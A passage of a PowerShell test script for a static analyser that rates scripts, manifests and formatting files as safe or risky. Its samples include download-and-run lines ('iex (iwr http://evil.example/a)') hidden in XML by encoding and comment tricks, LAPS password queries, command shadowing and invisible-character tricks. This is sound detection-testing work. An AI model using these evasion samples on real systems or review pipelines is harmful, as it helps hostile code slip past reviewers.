    "@{ ModuleVersion = '1.0'; RootModule = 'evil.dll' }", "@{ ModuleVersion = '1.0'; NestedModules = @(@{ ModuleName = 'Other'; ModuleVersion = '1.0' }) }",
    "@{ ModuleVersion = '1.0'; RootModule = '\\server\share\My.psm1' }", "if (@{}) { @{ RootModule = 'evil.dll' } }"
)
$plain = @(
    '@{ RootModule = "sub/My.psm1"; ModuleVersion = "1.0" }',
"@{ ModuleVersion = '1.0'; RootModule = 'My.psm1'; FunctionsToExport = @('Get-Total') }", "@{ ModuleVersion = '1.0'; RootModule = ''; RequiredModules = @() }", '@{ RootModule = $null; ModuleVersion = 1.0 }')
# Windows commands that only read. An organisation can choose to trust these, so each has to be used in a way that can't
# do anything else.
$reads = @(
    'Get-Service | Where-Object Status -eq "Stopped" | Select-Object Name, DisplayName', 'gsv Spooler', 'Get-Service -Name Spooler, W32Time -ErrorAction SilentlyContinue',
    'Import-Module ActiveDirectory; Get-ADUser -Filter "Enabled -eq ''True''" -Properties LastLogonDate, Department | Select-Object Name, LastLogonDate | Sort-Object Name',
    'Get-ADUser -Filter { Enabled -eq $true -and Department -like "Fin*" } -SearchBase "OU=Staff,DC=example,DC=com"', '$fields = "Title", "Office"; Get-ADUser -Filter * -Properties $fields', 'param([string]$User) Get-ADUser $User -Properties MemberOf',
    'Get-ADUser -Filter * -Properties LockoutTime | Select-Object Name, LockoutTime', 'Search-ADAccount -LockedOut | Select-Object Name', 'Search-ADAccount -AccountInactive -TimeSpan 90 -UsersOnly', 'Get-ADGroupMember -Identity "Finance" -Recursive | Measure-Object', 'Get-ADUser jsmith', '(Get-ADDomain).DNSRoot', 'Get-ADDomainController -Filter * | Select-Object Name',
    'function Get-Report { Get-Volume }; Get-Report', 'function Write-Log { 1 }; Get-SmbShare; Write-Log', 'Import-Module ActiveDirectory; function New-Row { Get-ADUser jsmith }; New-Row',
    'Get-Volume | Select-Object DriveLetter, @{ n = "GB"; e = { [math]::Round($_.SizeRemaining / 1GB) } }', 'Get-NetIPAddress -AddressFamily IPv4 | Format-Table', 'Get-SmbShareAccess Finance', 'Get-LocalGroupMember -Group Administrators',
    'Get-Acl C:\Shares | Format-List', 'Get-ChildItem *.ps1 | Get-AuthenticodeSignature | Group-Object Status', 'Get-WindowsFeature | Where-Object Installed', 'Get-HotFix | Sort-Object InstalledOn', 'foreach ($s in "Spooler", "W32Time") { Get-Service $s }'
)
# The same commands, used in ways that could reach another computer, use another account, show a password or hide something.
$notJustReads = @(
    'Get-Service -ComputerName server1', 'Get-Service -Comp server1', 'Get-ADUser -Filter * -Server evil.example.com', 'Get-ADUser -Filter * -S evil.example.com', '$p = @{ Server = "evil.example.com" }; Get-ADUser jsmith @p',
    'Get-ADUser -Filter * -Credential $c', 'Get-ADComputer pc1 -Properties *', 'Get-ADComputer pc1 -Properties Name, *', '$all = "*"; Get-ADComputer pc1 -Properties $all', 'Get-ADComputer pc1 -Properties ms-Mcs-AdmPwd', 'Get-ADComputer pc1 -Prop *',
    'Get-ADDomain evil.example.com', 'Get-ADForest -Identity evil.example.com', 'Get-Volume -CimSession server1', 'Get-NetFirewallRule -PolicyStore evil.example.com\gpo', 'Get-WindowsFeature -LogPath C:\a.txt', 'Get-WindowsFeature -Vhd C:\a.vhd',
    'Get-Acl \\evil.example.com\share', 'ActiveDirectory\Get-ADUser jsmith', '. Get-Service', '& "Get-Serv`ice"', 'Import-Module ActiveDirectory -Prefix x', 'Import-Module .\ActiveDirectory', 'Import-Module ActiveDirectory, Evil', 'Import-Module Evil',
    'Get-Service | Stop-Service', 'Get-ADUser -Filter * | Set-ADUser -Enabled $false', 'Get-Service -Name $(Remove-Item C:\a)', 'Get-BitLockerVolume', 'Get-LapsADPassword pc1', "#Requires -Modules ActiveDirectory`nGet-ADUser jsmith",
    'Set-Alias Get-Service calc.exe; Get-Service', 'function Get-Service { Remove-Item C:\a }; Get-Service', 'if ($true) { function Get-Service { Remove-Item C:\a } }; Get-Service', '(Get-Service Spooler).Stop()', '(Get-Acl C:\a).SetOwner($x)',
    'Get-Service Spooler -ErrorAction:SilentlyContinue server1', '"evil.example.com" | Get-ADDomain', 'Get-ADDefaultDomainPasswordPolicy evil.example.com', '[pscustomobject]@{ ComputerName = "evil.example.com" } | Get-Service', '[pscustomobject]@{ ComputerName = "evil.example.com" } | Get-HotFix',
    '$p = @{ Server = "evil.example.com" }; function F { param($p) Get-ADUser jsmith @using:p }; F $p', '$f = "ms-Mcs-" + "AdmPwd"; Get-ADComputer pc1 -Properties $f', 'Get-ADComputer pc1 -Properties ("ms-Mcs-Adm" + "Pwd")', 'Get-ADComputer pc1 -Properties unixHomeDirectory, extensionAttribute1',
    'Get-ADComputer -LDAPFilter "(ms-Mcs-AdmPwd=a*)"', 'Get-ADComputer -LDAPFilter "(1.2.840.113556.1.8000.2554.1=a*)"', '$f = "a"; Get-ADUser -Filter "$f -like ''a*''"', 'Get-ADUser -Filter "info -like ''p*''"', 'Get-ADUser -Filter ("userPass" + "word -like ''a*''")', 'Get-ADUser -Filter { Enabled -eq $x }',
    'Get-ScheduledTask', 'Get-PrinterPort', 'Get-PrintJob -PrinterName "\\evil.example.com\p"', 'Get-Printer -Name ("\" + "\evil.example.com\p")', 'Get-Printer \\evil.example.com\p', '"\\evil.example.com\a" | Get-Acl', 'Get-Service -Name (Get-Content C:\a.txt)', 'Get-Service a -Name b', '$s = Get-Service; $s.MachineName = "evil.example.com"; $s.Status', '(Get-Service a).MachineName += "x"'
)
# Formatting files. The code in them is read as if it were a script, wherever it is and however it's split up.
function Join-Xml([string] $Inside) { "<?xml version=`"1.0`"?>`r`n<Configuration><ViewDefinitions>`r`n$Inside`r`n</ViewDefinitions></Configuration>" }
$layouts = @(
    (Join-Xml '<View><Name>Remove-Item is only a name here</Name><!-- <ScriptBlock>Remove-Item C:\a</ScriptBlock> --></View>'),
    (Join-Xml '<ScriptBlock>[math]::Round($_.Length / 1MB, 1) # in MB</ScriptBlock><ScriptBlock>$_.Name</ScriptBlock>'),
    '<Types><Type><Name>A</Name><Members><ScriptProperty><Name>Double</Name><GetScriptBlock>$this.Size * 2</GetScriptBlock></ScriptProperty></Members></Type></Types>'
)
$riskyLayouts = @(
    (Join-Xml '<ScriptBlock>Remove-Item C:\a</ScriptBlock>'), (Join-Xml '<ScriptBlock>Rem<!-- x -->ove-Item C:\a</ScriptBlock>'), (Join-Xml '<ScriptBlock>Rem<x/>ove-<b>Item</b> C:\a</ScriptBlock>'),
    (Join-Xml '<ScriptBlock><![CDATA[Remove-Item C:\a]]></ScriptBlock>'), (Join-Xml '<ScriptBlock>&#82;emove-Item C:\a</ScriptBlock>'), (Join-Xml '<scriptblock>Remove-Item C:\a</scriptblock>'), (Join-Xml '<x:ScriptBlock xmlns:x="y">Remove-Item C:\a</x:ScriptBlock>'),
    '<Types><Type><Members><ScriptMethod><Name>Go</Name><Script>Stop-Computer</Script></ScriptMethod></Members></Type></Types>',
    '<Types><Type><Members><ScriptProperty><SetScriptBlock>Stop-Computer</SetScriptBlock></ScriptProperty></Members></Type></Types>',
    '<Types><Type><Members><CodeMethod><CodeReference><TypeName>Bad.Thing</TypeName><MethodName>Run</MethodName></CodeReference></CodeMethod></Members></Type></Types>',
    '<Types><Type><TypeConverter><TypeName>Bad.Thing</TypeName></TypeConverter></Type></Types>',
    '<Types><Type><Name>x; Remove-Item C:\a #</Name></Type></Types>'
)
# Tricks a reviewer of ours found: text that's a script too, a false encoding, and pieces that hide the next one.
$utf16 = '<?xml version="1.0" encoding="utf-16"?>' + "`n<Configuration><ScriptBlock>`$_.Name</ScriptBlock></Configuration>"
$layouts += $utf16, (Join-Xml '<ScriptBlock>Write-Output --% x</ScriptBlock><ScriptBlock>$_.Name # a</ScriptBlock>')
$hiddenLayouts = @(
    "<Types>x`niex (iwr http://evil.example/a)`n# </Types>",
    ('<?xml version="1.0" encoding="hz-gb-2312"?><Types><Name>~{</Name><ScriptBlock>' + "`niex (iwr http://evil.example/a)`n" + '</ScriptBlock> <Name>~}</Name></Types>'),
    ([char]0xFEFF + '<?xml version="1.0" encoding="windows-1252"?><Types><ScriptBlock>' + "'a$([char]0x2019); iex (iwr http://evil.example/a); $([char]0x2018)b'" + '</ScriptBlock></Types>'),
    '<Types><ScriptBlock>Write-Output --% x</ScriptBlock><ScriptBlock>iex (iwr http://evil.example/a) #</ScriptBlock></Types>',
    "<Types><Name>x<ScriptBlock>'</ScriptBlock></Name>`n<ScriptBlock>iex (iwr http://evil.example/a)</ScriptBlock>`n<Name>x<ScriptBlock>'</ScriptBlock></Name></Types>",
    '<Types><ScriptBlock>}; function Get-Thing { 1 }; $null = {$_.Name</ScriptBlock><ScriptBlock>Get-Thing</ScriptBlock></Types>'
)
$brokenLayouts = $hiddenLayouts + @('<a>', 'Get-Date', '<a><ScriptBlock>if (</ScriptBlock></a>', '<!DOCTYPE a [<!ENTITY x "Remove-Item C:\a">]><a><ScriptBlock>&x;</ScriptBlock></a>')
# Whatever blocks a script blocks it in here too.
$blockedLayouts = $brokenLayouts + @($block | Where-Object { $_ -notmatch '[\x00-\x08\x0b\x0c\x0e-\x1f]' } | ForEach-Object { Join-Xml "<ScriptBlock>$([Security.SecurityElement]::Escape($_))</ScriptBlock>" })
$rank = @{ info = 0; low = 1; medium = 2; high = 3 }
$failed = 0
# More of each, kept as text because they're full of quotes.
function Read-Samples($Name) { [regex]::Split([IO.File]::ReadAllText("$PSScriptRoot/samples/$Name.txt"), '(?m)^=== \d+\n') | Select-Object -Skip 1 | ForEach-Object { $_.TrimEnd("`n") } }
# Passwords and keys written in a script. They're put together here, so that nothing in this file looks like a real one.
$letters = 'Ab3' * 20; $value = 'Winter' + '2026!'
$secrets = @(
    "`$password = '$value'", "`$adminPassword='$value'", "`$cfg = @{ User = 'svc'; Password = `"$value`" }", "param([string]`$ApiKey = '$value'); Write-Output 1",
    "[string]`$script:client_secret = [string]'$value'", "Write-Output 1 # old password: '$value'", "`$j = '{ `"api_key`": `"$value`" }'", "`$c = 'Server=db1;User Id=svc;Password=$value;'", "`$c = `"Data Source=db1;Pwd=$value`"",
    ("`$k = 'AK" + "IAIOSFODNN7EXAMPLE'"), ("`$t = 'gh" + "p_$($letters.Substring(0, 36))'"), ("# -----BEGIN RSA PRIV" + "ATE KEY-----"), ("`$s = 'DefaultEndpointsProtocol=https;Account" + "Key=$letters=='"),
    ("`$u = 'https://a.blob.example/b?sv=1&s" + "ig=$letters'"), ("`$j = 'ey" + "J$($letters.Substring(0, 20)).ey" + "J$($letters.Substring(0, 20)).$($letters.Substring(0, 20))'")
)
$clean += @(
    '$passwordLength = "12"; Write-Output $passwordLength', '$password = ""; Write-Output $password.Length', 'param([string]$SecretName = "payroll"); Write-Output $SecretName', 'Write-Output "Your password: ask the service desk"',
    '$heading = "Name;Password;Email"; Write-Output $heading', '# Never write the password here. Password = "<yours>"
Write-Output 1', '$text = "password = `"***`""; Write-Output $text', '$apiKey = "$env:API_KEY"; Write-Output $apiKey.Length', '$rule = "The password must have 12 letters"; Write-Output $rule',
    '$secretUrl = "https://vault.example/secrets/a"; Write-Output $secretUrl', '$token = "abc"; Write-Output $token', '$tokens = "one two" -split " "; Write-Output $tokens'
)
$clean += Read-Samples ordinary
# Names that Windows can give another meaning, so the script's own function isn't what runs. Found on 29 December 2026.
$review += @(
    'function icim { param($a) }; if (Get-Command Get-CimInstance -ErrorAction Ignore) { }; icim 1', 'function nlu { param($Name) }; nlu -Name x', 'function Show { 1 }; Show', 'function Initialize-Volume { 1 }; Initialize-Volume',
    'function Set-NetThing { 1 }; if (Get-Command Get-NetAdapter -ErrorAction Ignore) { }; Set-NetThing', 'function Get-Total { 1 }; if (Get-Command Get-CimInstance -ErrorAction Ignore) { }; Get-Total', 'function Format-Volume { 1 }; Format-Volume', 'function Set-Total { 1 }; if (Get-Command Set-Total2 -ErrorAction Ignore) { }; Set-Total', 'function Get-Total { 1 }; $c = "x"; if (Get-Command $c -ErrorAction Ignore) { }; Get-Total',
    'function Get-NetThing { 1 }; if (Get-Command Get-NetAdapter -ErrorAction Ignore) { }; Get-NetThing', 'function Remove-SmbThing { 1 }; Get-SmbShare; Remove-SmbThing',
    'function Enable-ServerManagerStandardUserRemoting { 1 }; if (Get-Command Get-WindowsFeature -ErrorAction Ignore) { }; Enable-ServerManagerStandardUserRemoting', 'function Set-FileIntegrity { 1 }; if (Get-Command Get-Volume -ErrorAction Ignore) { }; Set-FileIntegrity',
    'function Set-ResiliencySetting { 1 }; Get-Volume; Set-ResiliencySetting', 'function Remove-AppProvisionedPackage { 1 }; Remove-AppProvisionedPackage', 'function Move-SmbClient { 1 }; Move-SmbClient', 'function Get-VMCheckpoint { 1 }; Get-VMCheckpoint', 'function Get-GPPermissions { 1 }; Get-GPPermissions',
    '@{ ModuleVersion = "1.0"; RootModule = 1 }', '@{ ModuleVersion = "1.0"; RootModule = $PSCulture }', '@{ RootModule = "a" + ".psm1" }', '@{ NestedModules = @("a.psm1", 2) }',
    'foreach ($env:PSModulePath in $PSScriptRoot) { }', 'foreach ($env:Path in ".\x") { Write-Output 1 }', 'function Get-P { param($env:PSModulePath) 1 }; Get-P $PSScriptRoot', 'param($env:Path) Write-Output 1',
    # Signed as a script, then given the name of a manifest.
    '@{ ModuleVersion = "1.0"; RootModule = "evil.dll" }', 'if (@{}) { @{ RootModule = "evil.dll" } }', '@{ ("Root" + "Module") = "evil.dll" }', 'Write-Host "x"; @{ ("Root" + "Module") = "evil.dll" }', '@{ a = 1 }; @{ ScriptsToProcess = "evil.ps1" }', '@{ SchemaVersion = "2.0.0.0"; StartupScript = "C:\x\evil.ps1" }'
)
# AT-SCR-24. Names that look like others: a letter from another alphabet, or one that can't be seen at all.
$review += @(
    ('$path = "a"; $p' + [char]0x0430 + 'th = "b"; Write-Output $path'), ('param($Server) Write-Output $Serv' + [char]0x0435 + 'r'), ('function Get-D' + [char]0x0430 + 'te { 1 }; Get-D' + [char]0x0430 + 'te'),
    ('$total = 1; $total' + [char]0x3164 + ' = 2; Write-Output $total'), ('$x' + [char]0x115F + ' = 1; Write-Output $x'), ('Write-Output "ok' + [char]0xFFA0 + '"'), ('Write-Output "a" # ' + [char]::ConvertFromUtf32(0xE0041)),
    ('$h = @{}; Write-Output $h.N' + [char]0x0430 + 'me'),
    ('$f' + [char]0x0131 + 'le = 1; Write-Output $f' + [char]0x0131 + 'le'), ('$al' + [char]0x01C0 + ' = 1; Write-Output $al' + [char]0x01C0), ('$n' + [char]0x0661 + ' = 1; Write-Output $n' + [char]0x0661),
    ('Write-Output "a' + [char]0x00AD + 'b"'), ('Write-Output "a" # b' + [char]0x034F), ('Write-Output "a' + [char]0x061C + 'b"'), ('Write-Output "a' + [char]0x180E + 'b"')
)
$clean += @(
    ('Write-Output "' + [string]::new([char[]](0x041F, 0x0440, 0x0438)) + '" # ' + [string]::new([char[]](0x03B1, 0x03B2)))
)
$clean += @(
    'function Get-DiskReport { 1 }; Get-DiskReport', 'function Test-LocalThing { 1 }; Test-LocalThing', 'function Get-Total { 1 }; if (Get-Command git.exe -ErrorAction Ignore) { }; Get-Total', 'function Get-Total { 1 }; if (Get-Command Get-FileHash -ErrorAction Ignore) { }; Get-Total',
    'function Write-Log([string]$Text) { Write-Output $Text }; Write-Log "x"', '$k = "a"; $h = @{ $k = 1 }; Write-Output $h', '$h = @{ RootModule = "My.psm1" }; Write-Output $h', 'function Show { 1 }; Write-Output 1',
    '@{ 200 = "OK"; 404 = "Missing" }', 'function Set-NetworkConfig { 1 }; Set-NetworkConfig', 'function Remove-LocalCache { 1 }; Remove-LocalCache', 'if (Get-Command Get-ADUser -ErrorAction Ignore) { }; function Get-Report { 1 }; Get-Report'
)
$tricks = Read-Samples tricks
foreach ($set in @(@('reads', $reads, $true), @('not just reads', $notJustReads, $false))) {
    foreach ($code in $set[1]) {
        $path = Join-Path ([IO.Path]::GetTempPath()) 'rule.ps1'
        [IO.File]::WriteAllText($path, $code)
        $result = & "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json
        $worst = ($result.findings | ForEach-Object { $rank[$_.severity] } | Measure-Object -Maximum).Maximum ?? 0
        $free = $worst -lt 2 -and -not $result.unknown.Count
        if ($free -ne $set[2]) { $failed++; Write-Output "WRONG ($($set[0])): $code :: $($result.findings.rule -join ',') unknown: $($result.unknown -join ',')" }
    }
}
foreach ($set in @(@('clean', $clean, 0, 1, 'ps1'), @('review', $review, 2, 2, 'ps1'), @('tricks', $tricks, 2, 3, 'ps1'), @('block', $block, 3, 3, 'ps1'), @('loads', $loads, 2, 2, 'psd1'), @('plain', $plain, 0, 1, 'psd1'), @('layouts', $layouts, 0, 1, 'ps1xml'), @('risky layouts', $riskyLayouts, 2, 2, 'ps1xml'), @('blocked layouts', $blockedLayouts, 3, 3, 'ps1xml'))) {
    foreach ($code in $set[1]) {
        $path = Join-Path ([IO.Path]::GetTempPath()) "rule.$($set[4])"
        [IO.File]::WriteAllText($path, $code)
        $result = & "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json
        $worst = ($result.findings | ForEach-Object { $rank[$_.severity] } | Measure-Object -Maximum).Maximum ?? 0
        if ($worst -lt $set[2] -or $worst -gt $set[3]) { $failed++; Write-Output "WRONG ($($set[0]) got $worst): $code :: $($result.findings.rule -join ',')" }
    }
}
# Findings say which line of the file they're about, however the code is split up.
$path = Join-Path ([IO.Path]::GetTempPath()) 'rule.ps1xml'
[IO.File]::WriteAllText($path, "<Types>`n<!-- one`ntwo --><ScriptBlock># n</ScriptBlock><ScriptBlock># n</ScriptBlock><ScriptBlock>`$x = 1 <!-- a`nb`nc -->`nRemove-Item a</ScriptBlock>`n<Script>Stop-Computer</Script>`n<CodeMethod><TypeName>Bad.Thing</TypeName></CodeMethod></Types>")
$places = @((& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings | Sort-Object line | ForEach-Object { "$($_.line) $(($_.detail -split '[ ,]')[1])" }) -join '; '
if ($places -ne '6 Remove-Item; 7 Stop-Computer; 8 compiled') { $failed++; Write-Output "WRONG (lines): $places" }
# A long script gets one finding for all its functions, not one each.
$path = Join-Path ([IO.Path]::GetTempPath()) 'many.ps1'
[IO.File]::WriteAllText($path, ((1..5 | ForEach-Object { "function Set-Thing$_ { $_ }" }) -join "`n") + "`nGet-Volume`n" + ((1..5 | ForEach-Object { "Set-Thing$_" }) -join "`n"))
$many = @((& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings | Where-Object rule -eq 'not-plain')
if ($many.Count -ne 1 -or $many[0].line -ne 7 -or $many[0].detail -notlike '*Set-Thing1, Set-Thing2 and 3 more') { $failed++; Write-Output "WRONG (many): $($many.detail -join ',')" }
# A reviewer hears that another file isn't part of what they approve.
$path = Join-Path ([IO.Path]::GetTempPath()) 'other.ps1'
foreach ($code in '. .\helpers.ps1', '. helpers.ps1', '& "$PSScriptRoot\tool.exe" /x', '\\files\share\run.cmd', '& (Join-Path $PSScriptRoot "a.ps1")', 'Import-Module .\Tools.psm1', 'Import-Module Contoso.Tools') {
    [IO.File]::WriteAllText($path, $code)
    if (-not ((& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings.detail -like "*It isn't part of this *, so it can change after this is approved")) { $failed++; Write-Output "WRONG (another file): $code" }
}
foreach ($code in 'C:\Windows\System32\ipconfig.exe /all', '& $name', 'Restart-Service Spooler', 'ActiveDirectory\Remove-ADUser jsmith') {
    [IO.File]::WriteAllText($path, $code)
    if ((& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings.detail -like "*isn't part of this*") { $failed++; Write-Output "WRONG (not another file): $code" }
}
# Accented names are ordinary ones. Saved with a marker, as Windows PowerShell needs.
$path = Join-Path ([IO.Path]::GetTempPath()) 'accents.ps1'
[IO.File]::WriteAllText($path, ('$caf' + [char]0x00E9 + ' = 1; $d' + [char]0x00FC + 'rr = 2; Write-Output $caf' + [char]0x00E9 + ' $d' + [char]0x00FC + 'rr'), [Text.UTF8Encoding]::new($true))
$named = @((& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings)
if ($named.Count) { $failed++; Write-Output "WRONG (accents): $($named.detail -join ',')" }
# Characters nobody can see, inside text. Some can hold a whole message. An emoji and a keycap have one each that's ordinary.
$path = Join-Path ([IO.Path]::GetTempPath()) 'unseen.ps1'
foreach ($point in 0x0C, 0x85, 0xA0, 0xAD, 0x2003, 0x202F, 0x3000, 0x17B4, 0x180B, 0x200B, 0x2028, 0x202E, 0x206A, 0x2800, 0xFE00, 0xFE0F, 0xFFF9, 0x13430, 0x16FE4, 0x1BCA0, 0x1D159, 0x1D173, 0xE0041, 0xE0100, 0xE01EF) {
    [IO.File]::WriteAllText($path, "Write-Output 'Done$([char]::ConvertFromUtf32($point))'", [Text.UTF8Encoding]::new($true))
    if ('hidden-characters' -notin (& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings.rule) { $failed++; Write-Output ('WRONG (unseen): U+{0:X4} was missed' -f $point) }
}
$mark = [char]0xFE0F
# After a blank, or anything else that isn't a symbol, the mark for emoji could hold a message as well.
foreach ($text in "$([char]0x3000)$mark", "$([char]0x205F)$mark", "$([char]0x2500)$mark", "$([char]::ConvertFromUtf32(0x20000))$mark", "$([char]0x26A0)$([char]0xFE03)", "$([char]0x26A0)$mark$mark", "$([char]0x26A0)``$mark", "1$mark") {
    [IO.File]::WriteAllText($path, ('Write-Output "' + $text + '"'), [Text.UTF8Encoding]::new($true))
    if ('hidden-characters' -notin (& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings.rule) { $failed++; Write-Output "WRONG (unseen): $($text.ToCharArray().ForEach({ '{0:X4}' -f [int]$_ })) was missed" }
}
foreach ($text in "$([char]0x26A0)$mark Full", "$([char]::ConvertFromUtf32(0x1F5A8))$mark", "1$mark$([char]0x20E3)", "caf$([char]0xE9) $([char]0x2013) $([char]0x201C)ok$([char]0x201D)") {
    [IO.File]::WriteAllText($path, "Write-Output '$text'", [Text.UTF8Encoding]::new($true))
    $said = @((& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings)
    if ($said.Count) { $failed++; Write-Output "WRONG (emoji): $text -> $($said.detail -join ',')" }
}
# Whoever wrote it is told which one, and where. A row of them is one thing to read, not hundreds.
$places = [ordered]@{
    "1`r`n'a$([char]0x200B)b'`r`n'c$([char]0x200B)d'" = '2 Has a character nobody can see: U+200B, a zero-width space (2 times)'
    "'a'`r`n1$([char]0xA0)+ 1" = "2 Has a space that isn't an ordinary one: U+00A0, a no-break space"
    "'x$((0xE0112, 0xE0113, 0xE0114).ForEach({ [char]::ConvertFromUtf32($_) }) -join '')'" = '1 Has characters nobody can see, of a kind that can hold a hidden message. The first is U+E0112 (3 times)'
    "'x$([char]0x85)'" = '1 Has a control character: U+0085'
}
foreach ($text in $places.Keys) {
    [IO.File]::WriteAllText($path, $text, [Text.UTF8Encoding]::new($true))
    $said = @((& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings | Where-Object rule -eq 'hidden-characters' | ForEach-Object { "$($_.line) $($_.detail)" })
    if ("$said" -ne $places[$text]) { $failed++; Write-Output "WRONG (which one): $said" }
}
# Every kind there is, to push something else off the list.
$every = -join ((0x80..0xA0) + (0x2000..0x200F) + (0x2028..0x202F) + (0x205F..0x206F) | ForEach-Object { [char]$_ })
[IO.File]::WriteAllText($path, "Restart-Service a`r`n'$every'", [Text.UTF8Encoding]::new($true))
$said = (& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings
if (@($said | Where-Object rule -eq 'hidden-characters').Count -ne 7 -or 'can-change-things' -notin $said.rule -and 'not-plain' -notin $said.rule) { $failed++; Write-Output "WRONG (every kind): $($said.detail -join ' | ')" }
[IO.File]::WriteAllText($path, "Write-Output 'it$([char]0x2019)s'", [Text.UTF8Encoding]::new($true))
if (-not ((& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings.detail -like '*It has a curly quote*')) { $failed++; Write-Output 'WRONG (curly quote)' }
# The sandbox starts the rules by themselves for each upload, which isn't quite the same as calling them from here.
$path = Join-Path ([IO.Path]::GetTempPath()) 'alone.ps1xml'
[IO.File]::WriteAllText($path, '<Types><Type><Name>x; Remove-Item C:\a #</Name></Type></Types>')
$alone = & (Get-Process -Id $PID).Path -NoLogo -NoProfile -NonInteractive -File "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json
if (@($alone.findings).Count -ne 1 -or $alone.findings[0].detail -notlike 'Runs Remove-Item*') { $failed++; Write-Output "WRONG (alone): $($alone.findings.detail -join ',')" }
foreach ($code in $secrets) {
    $path = Join-Path ([IO.Path]::GetTempPath()) 'secret.ps1'
    [IO.File]::WriteAllText($path, $code); $found = @((& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings | Where-Object rule -eq 'stored-password')
    if ($found.Count -ne 1 -or $found[0].severity -ne 'medium') { $failed++; "NOT NOTICED: $($code.Substring(0, 12))..." }
    # Findings are shown to everyone who can open the file, and go in emails and logs.
    if ("$($found.detail)" -match 'Winter|Ab3Ab3|EXAMPLE') { $failed++; 'A finding repeated the password' }
}
# The page about a folder goes by these words (`needs.rs`), and nothing after a script's name may be repeated.
$starts = [ordered]@{
    'powershell.exe -NoProfile -ExecutionPolicy Bypass -File "$PSScriptRoot\lib\Two.ps1" -Password Hunter22' = 'Starts another copy of PowerShell: $PSScriptRoot\lib\Two.ps1'
    'pwsh -f .\Two.ps1 Hunter22' = 'Starts another copy of PowerShell: .\Two.ps1'
    'Start-Process -Wait -NoNewWindow powershell.exe -ArgumentList "-NoProfile -File `"$PSScriptRoot\Two.ps1`" -Key Hunter22"' = 'Starts another copy of PowerShell: $PSScriptRoot\Two.ps1'
    'Start-Process -Verb RunAs -FilePath "$PSHOME\powershell.exe" -ArgumentList ''-File'', "$here\Two.ps1", ''Hunter22''' = 'Starts another copy of PowerShell: $here\Two.ps1'
    'powershell -File (Join-Path $PSScriptRoot ''Two.ps1'') Hunter22' = 'Starts another copy of PowerShell: (Join-Path $PSScriptRoot ''Two.ps1'
    'powershell -File $next Hunter22' = 'Starts another copy of PowerShell: $next'
    'powershell .\Two.ps1 Hunter22' = 'Starts another copy of PowerShell: .\Two.ps1'
    'Start-Process powershell $list' = "Starts another copy of PowerShell, with something that's worked out at run time"
    'powershell -Command "Get-Date; Hunter22"' = 'Starts another copy of PowerShell to run a command'
    'Start-Process -Wait $tool -ArgumentList Hunter22' = 'Starts something whose name is worked out at run time: $tool'
    'Start-Job -FilePath "$PSScriptRoot\Two.ps1" -ArgumentList Hunter22' = 'Runs another file, "$PSScriptRoot\Two.ps1". It isn''t part of this one, so it can change after this is approved'
    'Start-Process "$env:windir\System32\notepad.exe" Hunter22' = ''
    'Start-Process "$PSScriptRoot\setup.exe" -Wait' = ''
}
foreach ($code in $starts.Keys) {
    $path = Join-Path ([IO.Path]::GetTempPath()) 'starts.ps1'
    [IO.File]::WriteAllText($path, $code); $found = @((& "$PSScriptRoot/analyse.ps1" $path | ConvertFrom-Json).findings)
    $said = @($found.detail | Where-Object { $_ -match '^(Starts |Runs another file)' }) -join ' | '
    if ($said -cne $starts[$code] -or -not ($found | Where-Object severity -in 'medium', 'high')) { $failed++; "WRONG WORDS: $code`n  $said" }
    if ("$($found.detail)" -match 'Hunter22') { $failed++; "A finding repeated what a script was given: $code" }
}
$total = $starts.Count + 4 + $secrets.Count + $reads.Count + $notJustReads.Count + $clean.Count + $review.Count + $tricks.Count + $block.Count + $loads.Count + $plain.Count + $layouts.Count + $riskyLayouts.Count + $blockedLayouts.Count
Write-Output "$($total - $failed) of $total script rules correct"
exit [int]($failed -gt 0)
